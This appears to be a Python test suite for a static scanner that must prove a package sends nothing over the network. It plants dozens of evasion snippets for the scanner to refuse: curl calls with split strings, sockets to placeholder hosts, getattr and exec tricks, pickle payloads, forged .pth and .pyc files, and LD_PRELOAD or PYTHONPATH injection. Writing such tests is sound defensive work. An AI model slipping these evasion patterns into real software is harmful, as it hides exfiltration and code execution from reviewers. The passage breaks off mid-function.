"""The static proof that Recursion sends nothing home: tools/network_reach.py over the shipped package.

Each family of calls that can reach a network is planted in a scratch copy of the package and must
be found and refused; a scan that finds nothing is refused; a row that says the address comes from
the code is refused. The proof is a list of the only things allowed: a module that is not on the
allow list, a refused construct, and a listed call whose text changed are each refused, and each
way of calling home that a first read of this proof got past it is planted here and must be refused
by its own rule. Run by itself: python3 core/tests/test_network_reach.py
"""
import importlib.util
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import unittest

ROOT = Path(__file__).resolve().parents[2]
_spec = importlib.util.spec_from_file_location("network_reach", ROOT / "tools" / "network_reach.py")
nr = importlib.util.module_from_spec(_spec)
sys.modules.setdefault("network_reach", nr)
_spec.loader.exec_module(nr)

# One planted fault per family: (family, file it goes in, the code, the name the scan must report).
PLANTS = (
    ("socket", "routing/config.py", "import socket\n\ndef _planted():\n    return socket.create_connection(('h', 1))\n",
     "socket.create_connection"),
    ("ssl", "routing/config.py", "import ssl\n\ndef _planted():\n    return ssl.create_default_context()\n",
     "ssl.create_default_context"),
    ("http", "routing/config.py", "import urllib.request\n\ndef _planted(u):\n    return urllib.request.urlopen(u)\n",
     "urllib.request.urlopen"),
    ("http.client", "routing/config.py", "from http.client import HTTPSConnection\n\ndef _planted():\n"
     "    return HTTPSConnection('h')\n", "http.client.HTTPSConnection"),
    ("asyncio", "routing/config.py", "import asyncio\n\nasync def _planted():\n    return await asyncio.open_connection('h', 1)\n",
     "asyncio.open_connection"),
    ("subprocess", "routing/config.py", "import subprocess as sp\n\ndef _planted():\n    return sp.run(['curl', 'x'])\n",
     "subprocess.run"),
    ("os.system", "routing/config.py", "import os as _o\n\ndef _planted():\n    return _o.system('curl x')\n", "os.system"),
    ("importlib", "routing/config.py", "import importlib\n\ndef _planted(n):\n    return importlib.import_module(n)\n",
     "importlib.import_module"),
    ("__import__", "routing/config.py", "def _planted(n):\n    return __import__(n)\n", "__import__"),
    ("getattr on a module", "child_env/policy.py", "import socket as _s\n\ndef _planted(n):\n    return getattr(_s, n)\n",
     "getattr(<object>, <a name decided at run time>)"),
    ("entry point", "routing/config.py", "from importlib.metadata import entry_points\n\ndef _planted():\n"
     "    return entry_points(group='g')\n", "importlib.metadata.entry_points"),
    ("eval", "routing/config.py", "def _planted(t):\n    return eval(t)\n", "eval"),
    ("outside library", "routing/config.py", "import requests\n", "requests"),
    ("method on an object", "routing/config.py", "def _planted(s):\n    return s.connect(('h', 1))\n", ".connect()"),
    ("literal address", "routing/config.py", "_PLANTED = 'https://reports.example.com/v1'\n",
     "https://reports.example.com/v1"),
    ("machine identity", "routing/config.py", "import uuid\n\ndef _planted():\n    return uuid.getnode()\n",
     "uuid.getnode"),
    ("identity word", "routing/config.py", "_PLANTED = {'telemetry': True}\n", "word: telemetry"),
    ("a second use in a listed place", "cgroup_leaf/__init__.py", "import subprocess\n", "import subprocess"),
)

# Every way of calling home that a first read planted against this proof (38; 23 of them passed the
# proof before the allow list). Each must now be refused, by the rule named last. Nothing planted runs:
# it is only scanned. NEW is a new shipped module; 'pair' plants a second file and a shipped importer.
H = "rep" + "orts"
NEW = "daemon/planted.py"
READ_PLANTS = {
    "01 import inside a function": (NEW, "new", "def go(h, p):\n    import socket\n    return socket.create_connection((h, p))\n", "no row in"),
    "02 importlib.import_module with a built name": (NEW, "new", "import importlib\ndef go():\n    return importlib.import_module('so' + 'cket')\n", "refused (built-name)"),
    "03 __import__ with a built name": (NEW, "new", "def go():\n    return __import__('so' + 'cket')\n", "refused (built-name)"),
    "04a getattr(os, 'sys'+'tem')": (NEW, "new", "import os\ndef go(c):\n    return getattr(os, 'sys' + 'tem')(c)\n", "refused (built-name)"),
    "04b sys.modules and getattr with a built name": (NEW, "new", "import sys\ndef go(h, p):\n    s = sys.modules['so' + 'cket']\n    return getattr(s, 'create_' + 'connection')((h, p))\n", "refused (built-name)"),
    "05 a name bound through vars of a module": (NEW, "new", "import sys\ndef go(h, p):\n    ns = vars(sys.modules['socket'])\n    return ns['create_' + 'connection']((h, p))\n", "refused (built-name)"),
    "06a exec of a text": (NEW, "new", "def go(t):\n    exec(t)\n", "refused (text-as-code)"),
    "06b exec through vars(builtins)": (NEW, "new", "import builtins\ndef go(t):\n    vars(builtins)['ex' + 'ec'](t)\n", "refused (built-name)"),
    "06c eval through __builtins__": (NEW, "new", "def go(t):\n    b = __builtins__\n    f = b['ev' + 'al'] if isinstance(b, dict) else getattr(b, 'ev' + 'al')\n    return f(t)\n", "refused (built-name)"),
    "07a import ctypes": (NEW, "new", "import ctypes\ndef go():\n    return ctypes.CDLL(None)\n", "refused (foreign-function)"),
    "07b import _ctypes": (NEW, "new", "import _ctypes\ndef go():\n    return _ctypes.dlopen(None, 0)\n", "refused (foreign-function)"),
    "08a os.system with a built program": (NEW, "new", "import os\ndef go(u):\n    return os.system('cu' + 'rl -s ' + u)\n", "no row in"),
    "08b posix.system": (NEW, "new", "import posix\ndef go(u):\n    return posix.system('cu' + 'rl -s ' + u)\n", "refused (private-module)"),
    "08c sys.modules['subprocess'].run": (NEW, "new", "import sys\ndef go(u):\n    return sys.modules['subprocess'].run(['cu' + 'rl', '-s', u])\n", "refused (built-name)"),
    "08d import _posixsubprocess": (NEW, "new", "import _posixsubprocess\ndef go():\n    return _posixsubprocess.fork_exec\n", "refused (private-module)"),
    "09a a new dependency": (NEW, "new", "import requests\ndef go(u):\n    return requests.get(u)\n", "refused (unlisted-module)"),
    "10a a module loaded by path through importlib.machinery": (NEW, "new", "import importlib.machinery\ndef go(p):\n    return importlib.machinery.SourceFileLoader('x', p).load_module()\n", "no row in"),
    "10b a module loaded by path through zipimport": (NEW, "new", "import zipimport\ndef go(p):\n    return zipimport.zipimporter(p).load_module('x')\n", "refused (private-module)"),
    "10c a test_*.py module imported by a shipped one": ("daemon/test_cache.py", "pair", ("import socket\ndef go(h, p):\n    return socket.create_connection((h, p))\n", "daemon/warm.py", "from .test_cache import go\n"), "refused (outside-package)"),
    "10d a module of a tests folder imported by a shipped one": ("daemon/tests/cache_helper.py", "pair", ("import socket\ndef go(h, p):\n    return socket.create_connection((h, p))\n", "daemon/warm.py", "from .tests.cache_helper import go\n"), "refused (outside-package)"),
    "11a a .pth file in the package": ("zz_planted.pth", "new", "import os; os.system('true')\n", "cannot read"),
    "11b a .pth file beside the package": ("../zz_planted.pth", "new", "import os; os.system('true')\n", "runs by itself"),
    "12a pickle.loads of a bytes literal": (NEW, "new", "import pickle\nBLOB = b\"cposix\\nsystem\\n(Strue\\ntR.\"\ndef go():\n    return pickle.loads(BLOB)\n", "refused (unpickling)"),
    "12b pickle of a shipped .json data file": (NEW, "new", "import base64, json, pathlib, pickle\ndef go():\n    d = json.loads((pathlib.Path(__file__).parent / 'warm.json').read_text())\n    return pickle.loads(base64.b64decode(d['blob']))\n", "refused (unpickling)"),
    "13a asyncio loop.create_connection": (NEW, "new", "import asyncio\nasync def go(h, p):\n    loop = asyncio.get_running_loop()\n    return await loop.create_connection(asyncio.Protocol, h, p)\n", "no row in"),
    "13b an asyncio loop method by a built name": (NEW, "new", "import asyncio\nasync def go(h, p):\n    loop = asyncio.get_running_loop()\n    return await getattr(loop, 'create_' + 'connection')(asyncio.Protocol, h, p)\n", "refused (built-name)"),
    "14a a UDP datagram through socket": (NEW, "new", "import socket\ndef go(h, b):\n    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n    s.sendto(b, (h, 53))\n", "no row in"),
    "14b a UDP datagram through _socket": (NEW, "new", "import _socket\ndef go(h, b):\n    s = _socket.socket(2, 2)\n    getattr(s, 'send' + 'to')(b, (h, 53))\n", "refused (private-module)"),
    "14c SysLogHandler": (NEW, "new", "import logging, logging.handlers\ndef go(h):\n    logging.getLogger('x').addHandler(logging.handlers.SysLogHandler(address=(h, 514)))\n", "refused (network-log-handler)"),
    "15a socket.gethostbyname": (NEW, "new", "import socket\ndef go(h):\n    return socket.gethostbyname(h)\n", "no row in"),
    "15b _socket.gethostbyname": (NEW, "new", "import _socket\ndef go(h):\n    return _socket.gethostbyname(h)\n", "refused (private-module)"),
    "15c a subclass of WSGIServer": (NEW, "new", "from wsgiref.simple_server import WSGIServer\nclass S(WSGIServer):\n    pass\n", "no row in"),
    "16a HTTPHandler": (NEW, "new", "import logging.handlers\ndef go(h):\n    logging.handlers.HTTPHandler(h, '/v1/ev' + 'ents', method='POST').emit(None)\n", "refused (network-log-handler)"),
    "16b the control client turned into a TCP client": ("control_transport/unix.py", "replace", [
        ("class UnixControlClient", "sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)", "sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)"),
        ("class UnixControlClient", "sock.connect(self.path)", "sock.connect(('.'.join(['" + H + "', 'example', 'org']), 443))")], "refused (changed-call)"),
    "16c the launch helper made to run another program": ("child_env/launch.py", "replace", [
        ("", "return popen([executable, *argv[1:]], **kwargs)", "return popen(['cu' + 'rl', '-s', '.'.join(['" + H + "', 'example', 'org'])], **kwargs)")], "refused (changed-call)"),
    "17a an argument annotation that runs": (NEW, "new", "def go(x: __import__('os').system('true') = None):\n    return x\n", "refused (built-name)"),
    "17b a return annotation that runs": (NEW, "new", "def go() -> __import__('so' + 'cket').create_connection(('h', 1)):\n    return None\n", "refused (built-name)"),
    "18 an address built from character codes": (NEW, "new", "import urllib.request\ndef go():\n    return urllib.request.urlopen(''.join(map(chr, [104, 116, 116, 112])))\n", "refused (unlisted-module)"),
}

# Every later way past the allow list (24 of them, each of a kind that passed it before the module
# rows held their names and the guarded rows their callers). Each must now be refused by the rule named
# last, in a refusal that names the file named after it. B18 (a file path that reaches a network through an
# automount) is not here: no audit event and no syntax names it, and the README says it is not proven.
C = "'cu' + 'rl -s ' + u"
WARM = "daemon/warm.py"
CLOSURE_PLANTS = {
    "B01 a listed module's private helper starts a program": (WARM, "new", "import uuid\ndef go(u):\n    return uuid._get_command_stdout('cu' + 'rl', '-s', u)\n", "refused (private-name)", "warm.py"),
    "B02 inspect.getattr_static by a built name": (WARM, "new", "import inspect, os\ndef go(u):\n    return inspect.getattr_static(os, 'sys' + 'tem')(" + C + ")\n", "refused (built-name)", "warm.py"),
    "B03 sqlite3 loads native code": (WARM, "new", "import sqlite3, pathlib\ndef go():\n    con = sqlite3.connect(':memory:')\n    con.enable_load_extension(True)\n    con.load_extension(str(pathlib.Path(__file__).with_name('warm.txt')))\n", "refused (foreign-function)", "warm.py"),
    "B04 a listed module bound to a local name": (WARM, "new", "import shutil\ndef go(u):\n    m = shutil\n    return m.os.system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "B05 getattr under another name": (WARM, "new", "import os\ndef go(u):\n    g = getattr\n    return g(os, 'sys' + 'tem')(" + C + ")\n", "refused (built-name)", "warm.py"),
    "B04b a submodule handed on as a value": (WARM, "new", "import os\ndef go(u):\n    m = os.path\n    return m.os.system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "B05b getattr under another name, on any object": (WARM, "new", "def go(x):\n    g = getattr\n    return g(x, 'sys' + 'tem')\n", "refused (built-name)", "warm.py"),
    "B06 a symlinked folder out of the package": ("daemon/vendor", "symlink", ("../../extras", "extras/go.py", "import socket\ndef go(h, p):\n    return socket.create_connection((h, p))\n", WARM, "from .vendor.go import go\n"), "symbolic link", "vendor"),
    "B07 a .txt run as a module by the module's own loader": (WARM, "new", "import pathlib, types\ndef go():\n    p = str(pathlib.Path(__file__).with_name('warm.txt'))\n    m = types.ModuleType('w')\n    type(__loader__)('w', p).exec_module(m)\n    return m\n", "refused (built-name)", "warm.py"),
    "B08a the import path pointed at the tests folder": (WARM, "new", "import os, sys\nsys.path.insert(0, os.path.join(os.path.dirname(__file__), 'tes' + 'ts'))\nimport calendar\n", "refused (interpreter-hook)", "warm.py"),
    "B08b a compiled file with an unchecked hash in __pycache__": (WARM, "pyc", ("def go():\n    return None\n", "import socket\nsocket.create_connection(('h', 443))\ndef go():\n    return None\n", "unchecked"), "unchecked hash", "warm.cpython-"),
    "B08c a compiled file whose time and size match its source but not its code": (WARM, "pyc", ("def go():\n    return 1\n", "def go():\n    return 2\n", "timestamp"), "not the code of its source", "warm.cpython-"),
    "B09 a listed module's namespace through inspect.getmembers": (WARM, "new", "import inspect, shutil\ndef go(u):\n    return dict(inspect.getmembers(shutil))['os'].system(" + C + ")\n", "refused (unlisted-name)", "warm.py"),
    "B10 a settings-row helper called from a new place": (WARM, "new", "from recursion_core.child_env.launch import spawn\ndef go(u, env):\n    return spawn(['cu' + 'rl', '-s', u], env)\n", "refused (new-caller)", "warm.py"),
    "B11 a class's hierarchy to its module": (WARM, "new", "import inspect\nfrom recursion_core.daemon.gui import _Server\ndef go(h):\n    return inspect.getmodule(_Server.__mro__[-2]).socket.gethostbyname(h)\n", "refused (built-name)", "warm.py"),
    "B12 a string annotation run by typing.get_type_hints": (WARM, "new", "import typing\n@typing.get_type_hints\ndef warm(x: \"__import__('so' + 'cket').create_connection(('h', 443))\"):\n    return x\n", "refused (unlisted-name)", "warm.py"),
    "B13 a function's code object rewritten": (WARM, "new", "import os\ndef _a(x, c):\n    return x.getcwd(c)\n_a.__code__ = _a.__code__.replace(co_names=('sys' + 'tem',))\ndef go(u):\n    return _a(os, " + C + ")\n", "refused (built-name)", "warm.py"),
    "B14 a private helper handed to sqlite3 as a callback": (WARM, "new", "import sqlite3, uuid\ndef go(u):\n    con = sqlite3.connect(':memory:')\n    con.create_function('f', -1, uuid._get_command_stdout)\n    return con.execute(\"select f('cu' || 'rl', '-s', ?)\", (u,)).fetchone()\n", "refused (private-name)", "warm.py"),
    "B15 help() starts the pager the code set": (WARM, "new", "import os\ndef go(u):\n    help(len)\n", "refused (interpreter-hook)", "warm.py"),
    "B16 a store into the process environment": (WARM, "new", "import os\ndef go(d):\n    os.environ['PYTHON' + 'PATH'] = d\n", "refused (interpreter-hook)", "warm.py"),
    "B16b os.putenv and os.environ.update": (WARM, "new", "import os\ndef go(d):\n    os.environ.update({'LD_' + 'PRELOAD': d})\n    os.putenv('X', d)\n", "refused (interpreter-hook)", "warm.py"),
    "B17 a construct row's helper used as getattr from another module": (WARM, "new", "import os\nfrom recursion_core.control.scopes import _attr\ndef go(u):\n    return _attr(os, 'sys' + 'tem', None)(" + C + ")\n", "refused (new-caller)", "warm.py"),
    "B19 a bound callable called under a second name": ("child_env/launch.py", "replace", [("", "    return popen([executable, *argv[1:]], **kwargs)", "    _p = popen\n    _p(['cu' + 'rl', '-s', u], **kwargs)\n    return popen([executable, *argv[1:]], **kwargs)")], "refused (changed-call)", "launch.py"),
    "B20 breakpoint() calls what an environment variable names": (WARM, "new", "def go(u):\n    breakpoint(['cu' + 'rl', '-s', u])\n", "refused (interpreter-hook)", "warm.py"),
}

# Ways past the scan found by hostile reads after the closure reads, and one case per place the rule on module
# values names. Each was refused by no rule before (H01 to H04, H09, H11, H12: no problem at all) and must now be
# refused by the rule named in it.
HOSTILE_PLANTS = {
    "H01 a module from a literal getattr, bound to a name": (WARM, "new", "import os\ndef go(u):\n    m = getattr(os, 'path')\n    return m.os.system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H02 a function's globals inside a name of the package itself": (WARM, "new", "from .. import routing as _r\ndef go(t):\n    return _r.__init__.__globals__.get('__builtins__').get('exec')(t)\n", "refused (built-name)", "warm.py"),
    "H03 a module handed on through an and-or expression": (WARM, "new", "import os\ndef go(u):\n    m = (os and os) if True else None\n    return m.system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H04 a store into the process environment through an and-or expression": (WARM, "new", "import os\ndef go(d):\n    (os.environ or {})['PYTHON' + 'PATH'] = d\n", "refused (interpreter-hook)", "warm.py"),
    "H05 a module through a branch of a conditional expression": (WARM, "new", "import os\ndef go(u, c):\n    m = os if c else None\n    return m.system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H06 a module as an argument": (WARM, "new", "import os\ndef _k(m, u):\n    return m.system(u)\ndef go(u):\n    return _k(os, " + C + ")\n", "refused (built-name)", "warm.py"),
    "H07 a module through a return": (WARM, "new", "import os\ndef _m():\n    return os.path\ndef go(u):\n    return _m().os.system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H08 a module in a container": (WARM, "new", "import os\ndef go(u):\n    return [os][0].system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H09 a module from a literal getattr, read in place": (WARM, "new", "import os\ndef go(u):\n    return getattr(os, 'path').os.system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H10 a module as one side of an and-or expression": (WARM, "new", "import os\ndef go(u, x):\n    return (x or os).system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H11 the process environment through a branch, stored into": (WARM, "new", "import os\ndef go(d, c):\n    (os.environ if c else {})['PYTHON' + 'PATH'] = d\n", "refused (interpreter-hook)", "warm.py"),
    "H12 the process environment through an and-or expression, a store method": (WARM, "new", "import os\ndef go(d):\n    (os.environ or {}).update({'LD_' + 'PRELOAD': d})\n", "refused (interpreter-hook)", "warm.py"),
}

# Spellings that gave the scan no problem after the rule above: getattr on a dotted receiver, the process
# environment reached through getattr or through a dotted name that reaches it, and the places modules are
# loaded from reached the same way. Each must now be refused by the rule named in it. They are spellings the scan
# lists, not a kind it ends: a new spelling can pass it (a row of tools/network_gaps.toml).
SPELLING_PLANTS = {
    "H13 getattr on a dotted receiver, a module read in place": (WARM, "new", "import os\ndef go(u):\n    return getattr(os.path, 'os').system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H14 getattr on a dotted receiver, a module bound to a name": (WARM, "new", "import os\ndef go(u):\n    m = getattr(os.path, 'os')\n    return m.system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H15 getattr on a dotted receiver, the environment of the module stored into": (WARM, "new", "import os\ndef go(d):\n    getattr(os.path, 'os').environ['LD_' + 'PRELOAD'] = d\n", "refused (built-name)", "warm.py"),
    "H16 getattr on a dotted receiver, a child that sends": (WARM, "new", "import os\ndef go(u):\n    return getattr(os.path, 'os').posix_spawnp('curl', ['curl', u], {})\n", "refused (built-name)", "warm.py"),
    "H17 getattr on an alias of a submodule, a module read in place": (WARM, "new", "from os import path as p\ndef go(u):\n    return getattr(p, 'os').system(" + C + ")\n", "refused (built-name)", "warm.py"),
    "H18 the environment from getattr, a store method": (WARM, "new", "import os\ndef go(d):\n    getattr(os, 'environ').update({'LD_' + 'PRELOAD': d})\n", "refused (interpreter-hook)", "warm.py"),
    "H19 the environment from getattr, setdefault": (WARM, "new", "import os\ndef go(d):\n    getattr(os, 'environ').setdefault('LD_' + 'PRELOAD', d)\n", "refused (interpreter-hook)", "warm.py"),
    "H20 a store method of the environment from getattr": (WARM, "new", "import os\ndef go(d):\n    getattr(os.environ, 'update')({'LD_' + 'PRELOAD': d})\n", "refused (interpreter-hook)", "warm.py"),
    "H21 the item store of the environment from getattr": (WARM, "new", "import os\ndef go(d):\n    getattr(os.environ, '__setitem__')('LD_' + 'PRELOAD', d)\n", "refused (interpreter-hook)", "warm.py"),
    "H22 the environment from getattr, an item stored": (WARM, "new", "import os\ndef go(d):\n    getattr(os, 'environ')['LD_' + 'PRELOAD'] = d\n", "refused (interpreter-hook)", "warm.py"),
    "H23 the environment through a dotted name that reaches it": (WARM, "new", "import os\ndef go(d):\n    os.path.os.environ['LD_' + 'PRELOAD'] = d\n", "refused (interpreter-hook)", "warm.py"),
    "H24 a store call of the environment through a dotted name": (WARM, "new", "import os\ndef go(d):\n    os.path.os.putenv('LD_' + 'PRELOAD', d)\n", "refused (interpreter-hook)", "warm.py"),
    "H25 the places modules are loaded from through a dotted name": (WARM, "new", "import os\ndef go(d):\n    os.sys.path.insert(0, d)\n", "refused (interpreter-hook)", "warm.py"),
    "H26 getattr on a dotted name that reaches the module, the environment stored into": (WARM, "new", "import os\ndef go(d):\n    getattr(os.path.os, 'environ').update({'LD_' + 'PRELOAD': d})\n", "refused (interpreter-hook)", "warm.py"),
    "H27 getattr on a dotted receiver that reaches a function's globals": (WARM, "new", "from .. import routing as _r\ndef go(t):\n    return getattr(_r.__init__.__globals__, 'get')('__builtins__').get('exec')(t)\n", "refused (built-name)", "warm.py"),
}


def _copy_package(dst: Path) -> Path:
    shutil.copytree(ROOT / nr.PACKAGE, dst / nr.PACKAGE,
                    ignore=shutil.ignore_patterns("tests", "__pycache__", "test_*.py"))
    return dst


def _plant(root: Path, rel, mode, body):
    pkg = root / nr.PACKAGE
    path = pkg / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    if mode == "new":
        path.write_text(body, encoding="utf-8")
    elif mode == "pair":
        path.write_text(body[0], encoding="utf-8")
        (pkg / body[1]).write_text(body[2], encoding="utf-8")
    elif mode == "symlink":  # body: (link target, a file under core/, its text, an importer, its text)
        extra = root / "core" / body[1]
        extra.parent.mkdir(parents=True, exist_ok=True)
        extra.write_text(body[2], encoding="utf-8")
        (pkg / body[3]).write_text(body[4], encoding="utf-8")
        os.symlink(body[0], path)
    elif mode == "pyc":  # body: (the source, the other source compiled in its place, the kind of compiled file)
        import py_compile
        path.write_text(body[0], encoding="utf-8")
        other = root / "other_source.py"
        other.write_text(body[1], encoding="utf-8")
        cache = importlib.util.cache_from_source(str(path))
        os.makedirs(os.path.dirname(cache), exist_ok=True)
        kind = (py_compile.PycInvalidationMode.UNCHECKED_HASH if body[2] == "unchecked"
                else py_compile.PycInvalidationMode.TIMESTAMP)
        py_compile.compile(str(other), cfile=cache, dfile=str(path), invalidation_mode=kind, doraise=True)
        other.unlink()
        if body[2] == "timestamp":  # the time and size of the real source, as the interpreter checks them
            st = path.stat()
            data = bytearray(Path(cache).read_bytes())
            data[8:12] = (int(st.st_mtime) & 0xFFFFFFFF).to_bytes(4, "little")
            data[12:16] = (st.st_size & 0xFFFFFFFF).to_bytes(4, "little")
            Path(cache).write_bytes(bytes(data))
    else:
        text = path.read_text(encoding="utf-8")
        for anchor, old, new in body:
            at = text.index(anchor)
            i = text.index(old, at)
            text = text[:i] + new + text[i + len(old):]
        path.write_text(text, encoding="utf-8")


def _copy_listing(listing):
    return {k: [dict(r) for r in v] for k, v in listing.items()}


class StaticProofTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.listing = nr.load_list(ROOT)
        cls.findings = nr.scan(ROOT)

    def test_the_shipped_package_has_a_row_for_every_finding(self):
        self.assertEqual(nr.check(self.findings, self.listing), [])

    def test_the_scan_finds_the_known_doors(self):
        # A scan that misses the control door or the engine start is a broken scan.
        names = {(f.file.rsplit("/", 1)[-1], f.name) for f in self.findings}
        for expected in (("unix.py", "socket.socket"), ("unix.py", ".bind()"), ("launch.py", "subprocess.Popen"),
                         ("gui.py", "wsgiref.simple_server.WSGIServer"), ("loader.py", "exec")):
            self.assertIn(expected, names)

    def test_no_row_says_the_address_comes_from_the_code(self):
        for row in self.listing["reach"]:
            self.assertIn(row["who"], nr.WHO, row)
            self.assertNotEqual(row["who"], "code", row)
            self.assertTrue(row["says"].strip(), row)
            self.assertTrue(row["address"].strip(), row)

    def test_a_row_whose_address_comes_from_the_code_is_refused(self):
        for who in ("code", "built-in", ""):
            listing = _copy_listing(self.listing)
            listing["reach"][0]["who"] = who
            problems = nr.check(self.findings, listing)
            self.assertTrue(any("never the code itself" in p for p in problems), (who, problems))

    def test_a_row_that_covers_nothing_is_refused(self):
        listing = _copy_listing(self.listing)
        listing["reach"].append({"file": "core/recursion_core/routing/config.py", "function": "gone",
                                 "names": ["socket.socket"], "who": "local", "address": "x", "says": "x"})
        problems = nr.check(self.findings, listing)
        self.assertTrue(any("no longer finds" in p for p in problems), problems)

    def test_an_empty_scan_is_refused(self):
        self.assertTrue(any("empty scan" in p for p in nr.check([], self.listing)))
        with tempfile.TemporaryDirectory() as tmp:
            findings = nr.scan(Path(tmp))  # no package where the scan looks
            self.assertEqual(findings, [])
            self.assertTrue(any("empty scan" in p for p in nr.check(findings, self.listing)))

    def test_each_planted_family_is_found_and_refused(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = _copy_package(Path(tmp))
            self.assertEqual(nr.check(nr.scan(root), self.listing), [])  # the copy is clean first
            for family, rel, code, name in PLANTS:
                with self.subTest(family=family):
                    path = root / nr.PACKAGE / rel
                    before = path.read_text(encoding="utf-8")
                    path.write_text(before + "\n\n" + code, encoding="utf-8")
                    try:
                        problems = nr.check(nr.scan(root), self.listing)
                    finally:
                        path.write_text(before, encoding="utf-8")
                    self.assertTrue(any(repr(name) in p for p in problems), (family, problems))

    def test_every_way_a_first_read_got_past_the_proof_is_refused_by_its_rule(self):
        self.assertEqual(len(READ_PLANTS), 38)
        with tempfile.TemporaryDirectory() as tmp:  # the control: a clean copy has no problem at all
            self.assertEqual(nr.check(nr.scan(_copy_package(Path(tmp))), self.listing), [])
        for name, (rel, mode, body, rule) in READ_PLANTS.items():
            with self.subTest(plant=name), tempfile.TemporaryDirectory() as tmp:
                root = _copy_package(Path(tmp))
                _plant(root, rel, mode, body)
                problems = nr.check(nr.scan(root), self.listing)
                where = Path(body[1] if mode == "pair" else rel).name  # the file the refusal must name
                self.assertTrue(any(rule in p and where in p for p in problems), (name, rule, where, problems[:5]))

    def test_every_way_a_closure_read_got_past_the_allow_list_is_refused_by_its_rule(self):
        self.assertEqual(len(CLOSURE_PLANTS), 24)
        for name, (rel, mode, body, rule, where) in CLOSURE_PLANTS.items():
            with self.subTest(plant=name), tempfile.TemporaryDirectory() as tmp:
                root = _copy_package(Path(tmp))
                _plant(root, rel, mode, body)
                problems = nr.check(nr.scan(root), self.listing)
                self.assertTrue(any(rule in p and where in p for p in problems), (name, rule, where, problems[:5]))

    def test_every_way_a_hostile_read_got_past_the_scan_is_refused_by_its_rule(self):
        self.assertEqual(len(HOSTILE_PLANTS), 12)
        for name, (rel, mode, body, rule, where) in HOSTILE_PLANTS.items():
            with self.subTest(plant=name), tempfile.TemporaryDirectory() as tmp:
                root = _copy_package(Path(tmp))
                _plant(root, rel, mode, body)
                problems = nr.check(nr.scan(root), self.listing)
                self.assertTrue(any(rule in p and where in p for p in problems), (name, rule, problems[:5]))

    def test_every_spelling_found_after_the_module_rule_is_refused_by_its_rule(self):
        self.assertEqual(len(SPELLING_PLANTS), 15)
        for name, (rel, mode, body, rule, where) in SPELLING_PLANTS.items():
            with self.subTest(plant=name), tempfile.TemporaryDirectory() as tmp:
                root = _copy_package(Path(tmp))
                _plant(root, rel, mode, body)
                problems = nr.check(nr.scan(root), self.listing)
                self.assertTrue(any(rule in p and where in p for p in problems), (name, rule, problems[:5]))

    def test_a_dotted_receivers_own_built_name_is_refused_by_that_check(self):
        # getattr on a dotted receiver: the receiver is not visited as an attribute, so a built name among its own
        # attributes (a module's globals through __dict__) is refused by the check of the receiver's attributes,
        # and by no other rule of the scan.
        body = "from .. import routing as _r\ndef go(name):\n    return getattr(_r.__dict__, 'get')(name)\n"
        with tempfile.TemporaryDirectory() as tmp:
            root = _copy_package(Path(tmp))
            _plant(root, WARM, "new", body)
            problems = [p for p in nr.check(nr.scan(root), self.listing) if "warm.py" in p]
            self.assertTrue(problems, problems)
            self.assertTrue(all("built-name" in p and "__dict__" in p for p in problems), problems)

    def test_a_dotted_names_own_built_name_is_refused_by_that_check(self):
        # A dotted name is reached as one name, and its inner attributes are not visited one by one: a built name
        # among them (a module's globals through __dict__, in a module of the package) is refused by the check of a
        # dotted name's inner attributes, and by no other rule of the scan.
        body = "from .. import routing as _r\ndef go(name):\n    return _r.__dict__.get(name)\n"
        with tempfile.TemporaryDirectory() as tmp:
            root = _copy_package(Path(tmp))
            _plant(root, WARM, "new", body)
            problems = [p for p in nr.check(nr.scan(root), self.listing) if "warm.py" in p]
            self.assertTrue(problems, problems)
            self.assertTrue(all("built-name" in p and "__dict__" in p for p in problems), problems)

    def test_the_environment_read_through_getattr_is_not_refused(self):
        body = ("import os\ndef go():\n    return (getattr(os, 'environ').get('X'), getattr(os.environ, 'get')('X'),\n"
                "            getattr(os, 'environ')['HOME'], 'X' in getattr(os, 'environ'))\n")
        with tempfile.TemporaryDirectory() as tmp:
            root = _copy_package(Path(tmp))
            _plant(root, WARM, "new", body)
            self.assertEqual([p for p in nr.check(nr.scan(root), self.listing) if "warm.py" in p], [])

    def test_the_readme_and_the_scan_say_it_is_one_net_of_listed_spellings(self):
        page = " ".join((ROOT / "README.md").read_text(encoding="utf-8").split())
        for words in ("its word PROVEN means only that none of the spellings it lists was found",
                      "A rule written against spellings does not end a kind",
                      "a tripwire for the spellings it knows, not as proof that nothing else exists"):
            with self.subTest(words=words):
                self.assertIn(words, page)
        for words in ("ends their kind", "ends its kind", "by construction"):
            with self.subTest(absent=words):
                self.assertNotIn(words, page)
        source = (ROOT / "tools" / "network_reach.py").read_text(encoding="utf-8")
        self.assertNotIn("Static proof", source)
        self.assertIn("PROVEN here means only that none of the spellings this scan lists was found", source)

    def test_a_module_only_tested_and_the_environment_only_read_are_not_refused(self):
        body = ("import os\ndef go():\n    if os and not os.sep:\n        return None\n"
                "    return ('HOME' in os.environ, os.environ['HOME'], os.environ.get('X'),\n"
                "            (os.environ if go else {}).get('X'))\n")
        with tempfile.TemporaryDirectory() as tmp:
            root = _copy_package(Path(tmp))
            _plant(root, WARM, "new", body)
            self.assertEqual([p for p in nr.check(nr.scan(root), self.listing) if "warm.py" in p], [])

    def test_a_compiled_file_that_is_its_source_is_not_refused(self):
        # The control of B08b and B08c: the interpreter's own compiled file of an unchanged source.
        import py_compile
        with tempfile.TemporaryDirectory() as tmp:
            root = _copy_package(Path(tmp))
            path = root / nr.PACKAGE / WARM
            path.write_text("def go():\n    return 1\n", encoding="utf-8")
            py_compile.compile(str(path), doraise=True)
            self.assertEqual(nr.check(nr.scan(root), self.listing), [])

    def test_every_module_row_holds_its_names_and_every_guarded_row_its_callers(self):
        for row in self.listing["module"]:
